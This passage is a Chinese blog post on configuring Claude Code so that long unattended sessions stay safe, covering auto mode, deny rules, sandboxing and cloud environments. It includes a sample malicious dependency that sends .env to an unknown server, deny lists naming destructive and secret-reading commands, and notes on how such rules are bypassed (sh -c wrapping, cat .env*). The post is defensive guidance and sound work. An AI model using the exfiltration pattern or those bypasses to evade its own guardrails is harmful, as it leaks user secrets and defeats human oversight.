# 重新审视 Claude Code 的最佳实践

我们的最佳实践已经从提示词转移到了环境配置。下面介绍如何设置长时间运行的会话，使其更安全、始终专注于任务，并最终产出能通过你设置的检查的代码。

- 作者：Lydia Hallie（技术团队成员）
- 发布于：2026-12-16
- URL：<https://claude.dev/blog/rethinking-claude-code-best-practices/>

---

今年，我们对 Claude Code 的最佳实践发生了很大变化。过去，这些实践主要围绕[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)；你需要确保以正确的方式提示模型，并为它提供足够的上下文来开展工作。

现在它们更多地取决于[你的配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经非常擅长理解我们的意图，并能连续运行数小时，因此现在你需要确保这些长时间运行的会话以安全的方式进行，并且最终得到能够通过你自己验证的高质量代码。

这篇文章是给你*和* Claude 看的。你可以直接把它粘贴到会话中（其中有可以直接复制的示例提示词，还有[末尾的一条](../posts/rethinking-claude-code-best-practices/#give-claude-a-bigger-task)可以把这一切配置好！），不过我也希望你能花点时间读一读。其中很多内容取决于你自己的项目和目标，因此了解每个部分为什么存在会很有帮助。

今年早些时候，会话大致是这样的：

[视频：从起始方格到目标的一次运行，任务为“auth.test.ts 失败，你能修复吗？”；只执行了一次 Read。应用请求允许一次 Edit、测试和另一次 Edit，用户均允许；随后请求 git reset --hard，用户拒绝。然后该轮运行到达目标。](../media/rethinking-claude-code-best-practices/a48a58440ad395c7b5e969859ee29c7316a1cee518320a2dd3f3bf3a0193d95e.mp4)

我们会使用像 Opus 4.5 这样的模型，它在当时是一款很出色的模型，但放在今天来看，它会在早得多的阶段就停下来。它每次只能连续推进较短的一段，所以我们不得不不断提醒它“继续做下去”、纠正它、提醒它去做该做的事，并在我们的 CLAUDE.md 文件里加入类似 IMPORTANT 这样的内容。

而年初时，自动模式还不存在，因此几乎所有工具调用（如 `Edit` 或 `Bash`）都需要我们手动批准。又或者，你当时采用的是 `--dangerously-skip-permissions` 这种风险更高的做法。不管怎样，作为开发者，我们当时都深度参与其中：我们通常会在编写指令和/或批准每一步时，清楚 Claude 正在做什么。

不过，随着这些模型越来越擅长承担更大规模的任务，我们的会话方式也发生了变化。如今，Claude Code 团队中的许多成员都会同时运行多个会话，例如借助 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。其中一些会话会[在云端](../posts/claude-code-in-the-cloud/)运行数小时，并在过程中自行验证结果；我们甚至会让会话来编排其他会话。

[视频：八个会话槽位，每个都处于独立的云环境中。五个已经在运行，并检查自己的工作。一个人来回穿梭：启动一个新会话，审查并合并一个已完成的会话，再在原位置启动另一个，如此往复，同时其余会话继续运行。](../media/rethinking-claude-code-best-practices/90c24b78f0174b959503038690f9d16e74ece2e8453fec9733c64132c78178b3.mp4)

因此，最佳实践自然也随之改变。过去，这些实践假定我们会参与其中，负责引导会话、批准命令、拒绝操作、检查输出以及启动会话；但在这些长时间运行的会话中，每一步都这样做已经不再可行。随着模型能力不断提升，我们把更多工作交给 Claude，但引导、批准和检查依然不可或缺。

这意味着，每当我们跳出循环时，就需要由其他部分接管。接管它的可能是 **模型**、**运行框架**（也就是 Claude Code 本身），也可能是它运行所在的**环境**（例如你的笔记本电脑、沙箱或云端机器）。

因此，如果我们不需要对每条命令逐一审批，而且同时运行这么多会话，就会有两个问题：

- 如何确保它编写的代码仍然保持高质量？
- 最重要的是，如果这些会话在我们无人监督的情况下连续运行数小时，如何确保它们安全运行？

我们来借助这个旧会话梳理一下，看看需要做出哪些改动。我们将分四部分进行：引导、审批、检查和编排。

## 移除不必要的指令 {#remove-unnecessary-instructions}

**第 1 部分（共 4 部分）：转向**

过去我们总是不停地告诉 Claude 该做什么，其中很多内容最终都写进了我们的 CLAUDE.md。较旧的模型往往确实需要这样做，但像 Opus 5.5 这样的新模型在理解你的意图方面已经好得多。

如果你遵循了我们今年早些时候提出的最佳实践，CLAUDE.md 文件中可能仍会有类似 IMPORTANT 或 NEVER DO THIS 这样的内容。**如果你对较新的模型仍然像以前那样施加强约束，甚至可能适得其反。**

例如，假设你的 CLAUDE.md 中有 `IMPORTANT: always use the auth helper`。如今的模型已经不再需要这些内容，反而可能让它们[偏离正轨](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

[视频：一次面向目标的执行，带有一份六行的 CLAUDE.md。其中一行“重要：始终使用身份验证辅助函数”导致这次执行偏离路线，绕经 billing.ts、search.ts 和 settings.ts。/doctor prompt-audit 建议删掉针对较旧模型和某个已不存在文件的那些行，并改写那一行。应用这些修改后，只剩三行，执行过程便保持在既定路线上。](../media/rethinking-claude-code-best-practices/5fb348ce5a3f0bf23217fa3816083fd09b39ffef81133430bfe7d68a523ff3d4.mp4)

所以现在 Claude 会在你根本不希望它出现的地方使用那个辅助工具。要找出像这样的过时指令，我们提供了一个名为 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files) 的命令。它会将你的 CLAUDE.md 和 skills 与当前运行的模型对照检查，看看该模型不再需要哪些内容。在你明确指示之前，它不会更改任何内容。

具体情况因配置而异，但通常可以移除的内容如下：

| 应删除的内容 | 原因 |
| ---------------------------------------------------- | ---------------------------------------------------------------------------------------------------------- |
| 对代码的描述，例如文件夹结构 | Claude 本来就会读取代码，而你的描述很快就会过时 |
| “深入思考”或“全面细致” | 现在可以用 [effort level](https://code.claude.com/docs/en/model-config#adjust-effort-level) 来设置这一点 |
| 全大写的 IMPORTANT 和 MUST | Claude 会对这类强调作过宽泛的解释。规则可以保留，只是写成普通句子即可 |
| 分步骤的指令 | 只要知道目标，Claude 就能自行选择步骤。真正的流程，比如发布流程，更适合放在 skill 中 |
| 针对几个月前某个错误的修复 | 那可能出自另一个模型，所以先看看它是否还会再次出现 |
| 工具能检查的任何内容，例如格式 | 使用 linter 或 hook 后，这类检查每次都会执行，因此应先做好相应设置 |

你的 CLAUDE.md 文件实际上只应包含 Claude 无法从代码中看出的内容，例如某个服务仍在某处使用遗留源代码，但代码中并未直接引用它；或者运行测试的确切命令。其他内容，例如你使用的技术栈或该去哪里查看，都可以删除。

**试试看：** 运行 `/context`，查看你的 CLAUDE.md 文件占用了多少空间。这里还有[哪些内容值得告诉 Claude](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**需要更改的内容**

1. 你可以先运行 `/doctor prompt-audit`，然后逐项查看它提出的修改。每次切换到新模型时都值得再做一次，因为这时你的指令可能已经过时。
2. 对于确实保留的规则，最好告诉 Claude *为什么*。类似“在 API 路由中使用身份验证辅助函数，因为它会刷新过期令牌”这样的说法，也会告诉它哪些地方不需要该辅助函数。
3. CLAUDE.md 里的 never 或 always **仍然由模型自行判断**。所以，如果某条规则真的不能被打破，就应该把它写成 deny 规则、hook 或 CI 检查。我们后面会讲到这三种方式，不过你现在就可以让 Claude 把它们分门别类：

```prompt
I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.
```

## 让自动模式批准命令 {#let-auto-mode-approve-commands}

**第 2 部分（共 4 部分）：审批**

今年早些时候，Claude Code 以 **manual mode** 起步；在这种模式下，几乎每一次编辑和命令都需要你确认。现在你不再需要这样做，因为我们从 8 月开始将 [**auto mode**](https://claude.com/resources/articles/auto-mode-default-in-claude-code) 设为默认权限模式。

Auto mode 是一种权限模式，它会针对几乎所有不只是读取或编辑项目中文件的操作，运行一个单独的**分类器**（其实只是第二个模型）。

[视频：一次带有工具调用的运行，处于自动模式。Read and Edit 直接运行。分类器像一道防护盾，允许测试命令通过，并阻止 git reset --hard。](../media/rethinking-claude-code-best-practices/a1127a91cdaef8d6fa84537dffa06a5965dfc194c79d9f89488ddde7fa94335b.mp4)

它允许执行它认为安全的命令，例如运行测试，或安装锁定文件或清单中已有的依赖项。但默认情况下，如果你没有明确要求，它会阻止强制推送或 `git reset --hard` 之类的操作。

如果自动模式认为某条命令不安全，就会阻止它，Claude 可以尝试其他方法。如果这种情况连续发生三次（或累计发生二十次），它就会请求你批准该命令。

但现在我们又回到了起点：重新进入需要人工确认的循环，由我们自己批准命令。因此，如果你发现它总是阻止你确信安全的操作，可以在 `autoMode` 设置中[告诉它你信任哪些内容](https://code.claude.com/docs/en/auto-mode-config)。

**了解更多：** 运行 `claude auto-mode defaults` 查看内置规则，或查看[默认阻止和允许的内容](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还撰写了[深入解析](https://www.anthropic.com/engineering/claude-code-auto-mode)，介绍该分类器的工作原理。

因此，仅仅采用当前的默认配置，模型就接管了大部分方向把控，自动模式也接管了大部分审批工作。脱离人工闭环倒不难，但现在我们必须确保，在无人监督时，错误的命令或不当的改动不会造成实际损害。

### 了解自动模式的局限 {#know-the-limits-of-auto-mode}

到目前为止，像升级模型和使用 auto mode 这样的做法仍然依赖模型。在大多数情况下，模型会按你的要求执行，但这并不能保证一定如此。

在[我们 8 月发布的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)中，我们比较了自动模式与真人参与的效果。1,053 名付费测试人员在测试环境中执行任务；在每个会话进行到中途时，我们会把其中一个权限提示替换为一条明显危险的命令。只有约 14% 的人发现了这条命令。对于同样的这些命令，自动模式拦截了其中 89%。因此，在该测试中，自动模式在这方面的表现远远优于人类。

我们故意植入了那些危险命令，因此这些数字显示的是谁更擅长发现并拦截它们：自动模式，还是一路点击通过提示的人。不过，它们并不能告诉你在普通会话中这类命令出现的频率有多高，或者有多大比例会被放行。

**请记住：** 自动模式会降低风险，但并不能完全消除风险。对于生产基础设施变更之类的事项，你仍然需要亲自检查一下。稍后我们会讲到拒绝规则和沙箱等确定性检查，它们不依赖模型。

### 移除旧的允许规则 {#remove-your-old-allow-rules}

以前，当每一步都需要审批时，我们经常点击“是，且不再询问”。针对某条命令，Claude Code 会将该选择保存为一条 **允许规则**，所以你拥有的这类规则可能比想象中更多！你可以在 CLI 中运行 `/permissions`，或前往你的 `.claude/settings.local.json`，查看自己有哪些允许规则。

自动模式会忽略那些范围特别宽泛的规则，比如 `Bash(*)` 或 `Bash(python*)`，但更具体的规则仍然有效。像 `Bash(git push *)` 这样的规则也会匹配 `git push --force`，因此通常会直接执行，根本不会经过分类器。

### 告诉自动模式你信任哪些内容 {#tell-auto-mode-what-you-trust}

在大多数情况下，默认设置应该都没问题，但假设我们让它把某个改动发布到预发布环境。如果有人在把关，我们本来会直接批准推送到我们的部署仓库。但默认情况下，自动模式只信任你当前所在的文件夹以及该仓库的远程，所以它会阻止这一操作。

这时，这些 `autoMode` 设置就派上用场了。分类器本身是一个模型，因此我们可以直接用自然语言告诉它我们信任哪些仓库、存储桶和域名（`environment`），哪些操作是允许的（`allow`），哪些操作除非我们明确要求否则应予以阻止（`soft_deny`），以及哪些操作即使我们明确要求也应阻止（`hard_deny`）：

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

你要把它添加到 `~/.claude/settings.json`，这样它对你机器上的每个项目都生效。如果想保留 Anthropic 的默认规则，请务必把 `"$defaults"` 也保留在里面，因为否则你的列表会取代这些默认规则。

**试一试：** 你不必从零开始编写这些内容，`/auto-mode-setup` 会为你写出第一版。之后，`claude auto-mode critique` 会告诉你哪些规则含糊不清或冗余。以下是[所有可配置项](https://code.claude.com/docs/en/auto-mode-config)。

**需要更改的内容**

1. 你可以使用 `/permissions` 查看所有允许规则，因此请检查你使用的仓库，并删除不再需要的规则。
2. 然后运行 `/auto-mode-setup`。这些规则适用于你所有的仓库，因此在接受之前请务必阅读草稿。
3. 如果它仍然阻止了本应允许的操作，你可以在终端中 `/permissions` 的 **Recently blocked** 下找到它，并从那里让 Claude 重试。
4. Auto mode 也可以推送到你的默认分支。如果你更希望自己掌控这一点，可以在自己的文件中将 `Bash(git push *)` 添加到 `permissions.ask`。只是不要将它添加到仓库中，否则你的云端会话会卡在那里等你处理。

**值得了解**

- 你始终可以在终端中提示符的正下方看到当前所处的模式，并使用 Shift+Tab 切换。如果你使用的是 `claude -p`，则必须自行传入 `--permission-mode auto`。
- 如果你不想逐条检查所有允许规则，也可以在自己的文件中将 `autoMode.classifyAllShell` 设为 `true`，这样每个 shell 命令仍都会交由分类器处理。
- Auto mode 只审查 Claude 想执行的操作，因此它并不会让你不信任的仓库或包变得更安全。

## 为无法撤销的操作设置拒绝规则 {#set-deny-rules-for-what-you-cant-undo}

过去我们还在回路中时，负责说不的也是我们。如果你仍然想要同样程度的确定性，又不想自己动手实现，那就只能在 harness 中强制执行，也就是在 Claude Code 本身中实现。这时，我们较早的一项最佳实践仍然很重要，那就是权限设置。

如果你的项目中针对某个特定工具调用设置了[拒绝规则](https://code.claude.com/docs/en/permissions)，Claude Code 会在自动模式分类器检查该工具调用之前先检查这条规则。事实上，**如果某个工具调用匹配了拒绝规则，分类器根本不会看到它。**

例如，假设我们始终不想让 Claude 读取我们的 `.env` 文件。默认情况下，自动模式对此没有异议，因此会批准该操作。但如果我们添加一条拒绝规则，Claude 将无法再读取它，像 `cat .env` 这样的命令也无法打开它。

[视频：在一次自动模式运行中，Claude 读取 .env，这在默认情况下是允许的。在 .claude/settings.json 中加入 deny Read(/.env) 后，该读取会当场被阻止，运行继续推进直至达成目标。](../media/rethinking-claude-code-best-practices/eb95de4c718098806972eac0c62cfed8a0f7257fafccc2ff2973e8b743f9e9ea.mp4)

你还可以告诉 Claude“在我看过之前别推送”，分类器确实会将其视为一个边界。但它是从对话中读取这一信息的，所以在长时间会话中，这条消息可能会在压缩后消失。

### 确定哪些内容需要规则 {#decide-what-needs-a-rule}

如今模型能力已经很强，并非*所有事情*都需要规则。现在基本上可以归结为一个问题：**如果 Claude 有一次把这件事做错，你能撤回吗？** 答案取决于你的项目，不过这里有两个例子：

- 如果它写出了错误的代码，你仍然可以撤销，所以可以把这部分交给模型处理。
- 但如果它丢弃了你未提交的更改，或者读取了现在已经出现在会话记录中的密钥，你就无法挽回了，所以这仍然应该作为一条规则。

这些规则放在仓库根目录的 `.claude/settings.json` 中，这样你团队中的每个人都能获得它们：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

只需确保从仓库根目录启动 Claude Code。它只会在你启动它的文件夹中查找此文件，因此如果你从子文件夹启动，这些规则就不会生效。

Bash 规则只检查命令的文本。因此，我们的 `Bash(git checkout -- *)` 规则会阻止 `git checkout -- .`，但不会阻止 `git checkout .` 或 `sh -c 'git checkout -- .'`，尽管它们丢弃的是完全相同的更改。它们不匹配该规则，因此只会交由分类器处理。

**了解更多：** 以下是[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)和[Bash 规则不会匹配什么](https://code.claude.com/docs/en/permissions#bash-rule-limits)。`/rewind` 可以撤销 Claude 自身所做的文件编辑，但[不能撤销仅由 shell 命令修改的文件](https://code.claude.com/docs/en/checkpointing#limitations)。

**需要更改的内容**

1. 你的机密信息通常位于 git 忽略的文件中，因此你可以先列出这些文件，并为其中含有机密信息的文件添加 Read 规则：

```shell
git ls-files --others --ignored --exclude-standard --directory
```

2. 接下来，你需要为无法撤销的命令（例如 `Bash(npm publish *)`）制定 Bash 规则。你也可以让 Claude 查找这些命令：

```prompt
Go through our scripts, CI config and README, and list the commands that can't be undone here, so anything that publishes, deploys or deletes data. For each one, propose a deny rule for .claude/settings.json and tell me which other ways to run it wouldn't match. Don't run any of them, and leave my .env files closed. Just give me the list for now.
```

3. 对于家目录中的密钥，你可以在自己的文件中添加类似 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 的规则，这样它们在每个项目中都会生效。
4. 要确认是否生效，请在提交该文件之前启动一个新会话，看看它们是否出现在 `/permissions` 中。

**须知**

- Read 规则也会覆盖像 `cat`、`head` 和 `sed` 这样的命令，但前提是这些命令明确指定了该文件。因此，`grep -r` 或脚本仍然可以打印它，而 `cat .env*` 或 `source .env` 可以绕过该规则。
- `Read(/.env)` 只覆盖根目录下的文件，所以如果更多文件夹里也有这些文件，你需要 `Read(.env)`。像 `.env.production` 这样的内容仍需要单独写一行。
- 如果你安装了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可以批准调用；在某些配置中，它甚至会优先于 deny 规则。

## 在沙箱中运行命令 {#run-commands-in-a-sandbox}

拒绝规则只能看到命令本身，而看不到命令运行后的实际行为。`npm test` 看起来无害，也从未提到 `.env`，因此自动模式和我们的拒绝规则都会放行它。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

但一旦该脚本开始运行，它就会执行**并非你编写的代码**，例如你的依赖项，或 Claude 为了快速检查某些内容而自己编写的脚本。如果这些代码被攻陷，它可能会打开同一个 env 文件或读取你的 SSH 密钥，并将这些内容发送到一台你从未听说过的服务器。

[视频：一次包含单次工具调用的运行，该调用执行测试。其中包含测试运行器、src/auth/auth.test.ts，以及 node_modules/some-package/index.js 这段你并未编写的代码；它可以访问 .env、\~/.ssh 和 collector.example。在沙箱的约束下，deny 规则阻断了对这两个文件的访问，该主机未获批准，但运行仍达成目标。](../media/rethinking-claude-code-best-practices/c3df127a77a582b55edde7ffafea5541dab658c2fa79fa798f9b6c7a1f44deb1.mp4)

如果我们仍需要人工参与，大概会直接点击“允许”，因为**权限只是决定工具调用是否会执行**，没什么可拒绝的。

我们也不能直接屏蔽 `npm test`，因为这是 Claude 检查自身工作的一部分。因此，我们想要限制它的副作用，而这意味着要限制它运行的环境。

### 限制命令可访问的范围 {#limit-what-a-command-can-reach}

在你自己的机器上，这正是内置[沙箱](https://code.claude.com/docs/en/sandboxing)的作用，你可以通过 `/sandbox` 启用它。Claude 仍然运行 `npm test`，但现在由你决定它可以读取哪些文件、可以写入哪些文件夹，以及可以访问哪些主机。操作系统会对该命令启动的一切强制执行这些限制，包括那个依赖项。

在没有沙箱的情况下，Claude Code 会在命令运行前检查我们的 `.env` 拒绝规则。它在那里看到的只有 `npm test`，因此并不知道该脚本最终会打开哪些文件。但开启沙箱后，同一条规则还会在操作系统层面强制执行。因此现在，当该依赖项试图打开我们的 env 文件时，会被直接拦下。

| 依赖项尝试执行的操作 | 没有沙箱时 | 使用沙箱时 |
| ---------------------------------------- | ------------------- | -------------------------------------------- |
| 打开你的 `.env` | 可行 | 被你的拒绝规则阻止 |
| 写入项目之外的位置 | 可行 | 默认阻止，临时文件夹除外 |
| 向服务器发送数据 | 可行 | 被阻止，除非已允许该主机 |
| 读取你的 SSH 密钥 | 可行 | 默认阻止 |
| 读取你在 shell 中导出的令牌 | 可行 | 仍然可行，直到你为它们添加规则 |

**请记住：** 沙箱善于发现错误，但它[不是安全边界](https://code.claude.com/docs/en/sandboxing)，因此恶意代码仍可能找到绕过它的方法。默认情况下，其中的命令仍能读取你本机上的大部分内容。在自动模式下，这些命令可以访问你或分类器允许的任何主机。某些桌面会话（以及旧版本）尚未阻止访问你的 SSH 密钥，因此请继续遵守前面提到过的那条 `Read(~/.ssh/**)` 规则。

完成下方方框中的第一步后，你可以在 `~/.claude/settings.json` 中按如下方式设置：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 关闭 `autoAllowBashIfSandboxed` 后，你的命令仍会经过你设置的规则和分类器。
- 关闭 `allowUnsandboxedCommands` 时，你会进入严格模式，因此 Claude 不能直接在沙箱外重试该命令。
- 启用 `failIfUnavailable` 后，如果沙箱无法启动，Claude Code 就不会启动。
- 此外，你在 `credentials.envVars` 中列出的任何内容，都会在沙箱内运行命令之前被移除。

请记住，一个仓库可以有自己的 `.claude/settings.json`，而该文件可以放宽这些设置，甚至关闭沙箱。因此，克隆仓库时，请在其中启动 Claude 之前先查看该文件。

**试一试：** 你可以用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 只在一个会话中试试这个。要验证是否生效，可以让 Claude 运行 `touch ../hello.txt`。这只是在项目目录的上一级添加一个空文件，因此它[应当失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**需要更改的内容**

1. 在沙箱中，通过 SSH 使用 Git 会失效，因为你的 SSH 密钥默认会被阻止。HTTPS 通常仍然可用，但这样一来你的测试也会使用该登录方式，因此最好由你自己执行 push，或者只针对该仓库使用 token。
2. 现在可以添加相应设置了：在 shell 中为每个 token 写一行，并为导出这些 token 的文件添加一条 Read 规则。如果你使用 Linux 或 WSL2，必须先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙箱，因此可以跳过这一步。
3. 然后让 Claude 在新会话中运行你的测试和构建，这样你就能立即看到哪些地方出了问题。如果某项操作因为无法再读取你的机密信息而失败，就让 Claude 为其设置假值。

**值得了解**

- 如果有些主机是你始终需要的，可以将它们添加到 `sandbox.network.allowedDomains`。如果不希望分类器允许其他任何主机，也可以在自己的文件中将 `sandbox.network.strictAllowlist` 设置为 `true`。
- 有些工具就是无法在其中运行，因此可以将它们添加到 `sandbox.excludedCommands`。不过，这些工具会在没有沙箱的情况下运行，所以你绝不要把测试运行器或类似 `"docker *"` 这样覆盖面很广的东西放入该列表。
- 数据库在其中比较麻烦，因此将这些测试放到云环境中运行更容易。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)涵盖了 Docker、`gh` 和 localhost。

## 在云端运行长时间会话 {#run-long-sessions-in-the-cloud}

沙箱仅覆盖 Claude 运行的 shell 命令，以及这些命令启动的一切。Claude 自带的文件工具、你的 MCP 服务器和 hooks 都在沙箱之外运行，因此会话的其余部分仍然在你的本机上运行，并可使用本机上的所有内容。

理想情况下，你希望整套流程运行在一个从一开始就没有这些干扰的环境中。这就是[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)：它能让 Claude 在单独的机器上运行，并使用仓库的全新副本。即使你合上笔记本电脑，它也会继续运行；对于这些往往要运行数小时的会话来说，这一点正是你所需要的。

[视频：你的机器：沙箱内是 Bash 命令及其子进程，沙箱外是 Read、Edit、WebFetch、MCP 服务器和 hooks。随后是云端会话：一个包含一次运行和你的仓库全新副本的盒子。上面没有你的 .env、SSH 密钥和 GitHub token，而且即使你的笔记本合上，它也能达成目标。](../media/rethinking-claude-code-best-practices/aa54a078c1ac10513f9388ae7f2cb2bc922cb0156b4b46972bf3682627079aa1.mp4)

这会自动解决 env 文件的问题，因为它不在 git 中（前提是你从未提交过它！），你的 SSH 密钥也不在 git 中。

Claude 仍然可以推送你的代码，但默认情况下，你的 GitHub token 也不在那里。它只会在请求离开本机后才被添加进去。

如果它需要 API 密钥（Claude API 的密钥除外），你可以将其添加为网络机密，这样 Claude 就可以使用它，而无需看到该密钥。默认情况下，网络访问仅限于软件包注册表和 GitHub 等，因此要让 Claude 访问其他主机，必须在你的环境中显式添加相应域名。

**了解更多：** 你可以详细了解[云端会话的隔离方式](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果你更想使用容器或自己的虚拟机，也可以[对比各种方案](https://code.claude.com/docs/en/sandbox-environments)。

### 配置你的环境 {#set-up-your-environment}

那台机器上有什么、它能访问哪些资源，都取决于你的[云环境](https://code.claude.com/docs/en/cloud-environments)。一开始会有一个默认环境，但最好为每个项目各创建一个。通常你只需让 Claude 来完成设置（本节末尾有一个相应的提示词）。不过，最终需要你来批准它，所以最好了解四个关键设置：

| 设置 | 其中填写的内容 |
| --------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Network access | 它可以访问的主机：**None**、**Limited** 或 **Full**。默认是 Limited。只要勾选 **Allow package managers**，它就允许访问一个内置列表（从包注册表和 GitHub 到 AWS），外加你在 **Allowed domains** 下添加的任何内容 |
| Setup script | 机器上尚未安装的工具。它会在 Claude 启动前运行，结果会被缓存 |
| Environment variables | 配置和测试值。Claude 可以读取这些值，因此不要放入真正的机密信息 |
| Network secrets | API 密钥。密钥会在请求离开本机后添加，因此 Claude 可以使用它而无需看到密钥 |

**请注意：** Claude 可以帮你配置环境。如果你更想自己操作，请前往 [claude.ai/code](https://claude.ai/code)，点击消息框下方的第一个按钮，然后选择 **New environment**。

这台机器始终运行 Ubuntu（除非你自托管），并且已经预装了常见语言环境、Docker、Postgres、Redis 和 Chrome，所以通常不需要太多额外配置。但如果你有一个带数据库和预发布 API 的应用，你的环境可能如下所示：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动会话 {#start-a-session}

在浏览器中，你可以在消息框下方选择环境、仓库和分支，将模式设置为 **Auto**，然后发送提示词。在终端中，你需要先运行一次 `/remote-env` 来选择环境，之后只需一条命令：

```shell
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这会从 GitHub 克隆你当前所在的分支，所以请先推送。如果该分支不在 GitHub 上，会话仍会启动，只是不会从你的分支启动，因此可能缺少你的 hook 和规则。

确认模式显示为 Auto，然后你就可以合上笔记本电脑了！你可以在 claude.ai/code 或移动应用中继续查看。完成后，在那里打开 diff，留下评论，然后点击 **Create PR**。

**试一试：** 如果你在笔记本电脑上缺少某些内容，这里列出了[实际会保留下来的内容](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。你也可以让 Claude 运行 `check-tools`，查看已安装的内容。

### 限制可离开机器的内容 {#limit-what-can-leave-the-machine}

因此，借助云端会话，即使合上笔记本电脑，我们也可以运行这些长时间运行的会话。机器本身是一次性的，但离开它的东西并非如此，比如它推送的提交，或它通过连接器发送的消息。

Auto mode 仍会阻止强制推送、提交中夹带密钥之类的情况，而且我们的 deny 规则会随仓库一起提供，但你还想再限制三件事：

- 尽量把密钥的权限范围限制到最小，因为只要密钥允许，Claude 就能用它执行任何操作。
- 在开始实际任务之前，先[保护你的默认分支](../posts/rethinking-claude-code-best-practices/#run-the-same-ci-on-every-pr)，因为在 GitHub 看来，推送的人仍然是你。
- 对于私有代码，取消勾选 **Allow package managers**，只列出你需要的域名（你的包仓库域名也要列出），因为任何人都可能向[默认列表](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)中的某些主机上传内容。

**请记住：** 你的 `~/.claude/settings.json` 保留在本地电脑上，因此云会话并不知道你告诉 auto mode 要信任哪些内容。如果 Claude 需要使用仓库之外的内容，只需在提示词中明确说明，例如 "push this to acme/deploy"。

**需要更改的内容**

1. 前往 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在你的仓库中安装 Claude GitHub App。
2. 在给它安排真正的任务之前，先启动一个仅用于搭建环境的会话。Claude 会显示需要你批准的内容，而你的密钥会填写到表单中，因此它看不到这些密钥。

```prompt
Set up a cloud environment for this repo. Install the dependencies and run the tests as they are, without changing, mocking or skipping anything, because a failure tells us what's missing.
Then add what's needed: only the hosts we really use, commands for the setup script, environment variables with test values, and a network secret for every API that needs a real key. Include anything you had to install or start yourself. If you can't change the environment from here, give me the list instead.
```

3. 查看你批准的内容，尤其是 hosts。如果 Claude 改为给你一个列表，就创建一个环境并自行添加。
4. 在新会话中再次运行测试，直到得到与笔记本电脑上相同的结果。并关闭它不需要的连接器。

**须知**

- 此项需要 Pro、Max、Ultra、Team 或 Enterprise 套餐（在 Enterprise 上取决于你的席位）。它不兼容 API 密钥、云服务商、Zero Data Retention 或客户管理的加密密钥；在 HIPAA 场景下，你的组织必须先完成设置。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)（Beta 版）的工作方式略有不同。
- GitHub、你的连接器（在你自己的环境中）、Anthropic API（用于 Claude Code 自身请求）以及 [网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets) 中的主机始终可达，即使在 None 下也是如此。
- 如果设置脚本失败，从网页版、桌面版或移动应用启动的会话仍会启动，只是不会包含安装失败的内容，因此第一次请检查输出。从 CLI 或 Slack 启动时，它可能启动失败。此外，只有耗时不到约五分钟时，它才会被缓存。
- 在所有套餐中，你都可以向自己的环境添加密钥。在 Team 和 Enterprise 中，如果你不是 Owner，则会看到简化表单（仅限一个主机，不支持通配符）。只有 Owner 可以将它们添加到共享环境。
- 会话启动时，Postgres 之类的服务尚未运行，因此我们会稍后在 `scripts/check.sh` 中启动它们。
- 如果你的仓库未安装 GitHub App，`claude --cloud` 会改为上传本地仓库，包括已跟踪文件中未提交的更改。
- 只有当会话包含一个仓库时，你的拒绝规则和 hooks 才会随会话一起提供。它们也不涵盖内置 GitHub 工具，因此真正阻止合并的是你的分支规则。

## 添加 Claude 必须通过的检查 {#add-checks-claude-has-to-pass}

**第 3 部分，共 4 部分：检查**

